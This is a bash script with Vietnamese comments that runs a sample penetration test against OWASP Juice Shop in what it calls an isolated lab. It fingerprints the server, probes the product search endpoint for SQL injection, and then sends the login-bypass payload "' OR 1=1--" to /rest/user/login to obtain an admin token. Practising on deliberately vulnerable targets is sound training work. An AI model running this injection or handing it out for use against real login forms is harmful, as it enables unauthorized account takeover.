#!/bin/bash
# Lượt pentest mẫu trên OWASP Juice Shop (target bia tập, trong lab cô lập).
T="http://target:3000"

echo "============================================================"
echo "### 1. FINGERPRINT — nhận diện công nghệ"
echo "============================================================"
whatweb -q "$T" 2>/dev/null | tr ',' '\n' | sed 's/^ *//' | head -20

echo
echo "============================================================"
echo "### 2. RECON API — endpoint tìm kiếm sản phẩm (REST)"
echo "============================================================"
echo "GET /rest/products/search?q=apple  (200 ký tự đầu):"
curl -s "$T/rest/products/search?q=apple" | head -c 200
echo

echo
echo "============================================================"
echo "### 3. THĂM DÒ SQLi — nhét dấu nháy đơn để xem có vỡ query"
echo "============================================================"
echo "GET /rest/products/search?q='   (xem có lỗi SQL lộ ra không):"
curl -s "$T/rest/products/search?q='" | head -c 300
echo

echo
echo "============================================================"
echo "### 4. KHAI THÁC — SQLi login bypass (đăng nhập không cần mật khẩu)"
echo "============================================================"
# Payload: email = ' OR 1=1--  -> comment phần kiểm mật khẩu, trả về user đầu (admin)
cat > /tmp/login.json <<'JSON'
{"email":"' OR 1=1--","password":"wrongpass"}
JSON
echo "POST /rest/user/login  body:"; cat /tmp/login.json
echo
echo "--- Phản hồi (nếu có token => đã bypass đăng nhập) ---"
curl -s -X POST "$T/rest/user/login" \
  -H "Content-Type: application/json" \
  --data @/tmp/login.json | head -c 600
echo
echo
echo "[xong lượt mẫu]"
